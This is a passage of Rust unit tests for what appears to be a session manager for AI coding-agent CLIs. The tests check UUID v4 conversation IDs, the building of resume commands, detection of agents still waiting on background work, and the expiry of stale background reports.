    fn conversation_ids_are_uuid_v4() {
        let id = conversation_id();
        let parts: Vec<&str> = id.split('-').collect();
        let lengths: Vec<usize> = parts.iter().map(|p| p.len()).collect();
        assert_eq!(lengths, [8, 4, 4, 4, 12], "{id}");
        assert!(id.chars().all(|c| c == '-' || c.is_ascii_hexdigit() && !c.is_uppercase()));
        assert!(parts[2].starts_with('4'), "version 4: {id}");
        assert!(matches!(parts[3].as_bytes()[0], b'8' | b'9' | b'a' | b'b'), "variant: {id}");
        let many: std::collections::HashSet<String> = (0..500).map(|_| conversation_id()).collect();
        assert_eq!(many.len(), 500);
    }

    #[test]
    fn an_id_with_no_conversation_yet_starts_it_again_instead_of_continuing_another() {
        assert_eq!(
            wake_command("claude-x", None, Some("a")),
            "claude-x --resume a || claude-x --session-id a || claude-x"
        );
        assert_eq!(
            wake_command("claude-x", Some("claude"), Some("a")),
            "claude --resume a || claude --session-id a || claude"
        );
        assert_eq!(wake_command("claude-x", Some("codex"), Some("a")), "codex");
        assert_eq!(wake_command("claude-x", Some(SHELL), Some("a")), "");
        assert_eq!(wake_command("claude-x", None, None), "claude-x");
    }

    #[test]
    fn a_turn_waiting_for_background_agents_is_still_working() {
        let screen = "● done\n\n✻ Waiting for 1 background agent to finish\n\n❯ ";
        assert!(waits_for_background_agents(screen));
        assert_eq!(settle_report(Some(State::Done), true), Some(State::Working));
    }

    #[test]
    fn a_finished_turn_with_no_background_agents_stays_done() {
        assert!(!waits_for_background_agents("● all set\n\n❯ "));
        assert_eq!(settle_report(Some(State::Done), false), Some(State::Done));
        assert_eq!(settle_report(Some(State::NeedsYou), true), Some(State::NeedsYou));
        assert_eq!(settle_report(None, true), None);
    }

    #[test]
    fn an_old_report_does_not_believe_the_background_line() {
        assert!(background_running(true, Some(30_000)));
        assert!(!background_running(true, Some(BACKGROUND_REPORT_MS + 1)), "a day-old report");
        assert!(!background_running(true, None));
        assert!(!background_running(false, Some(0)));
    }
}
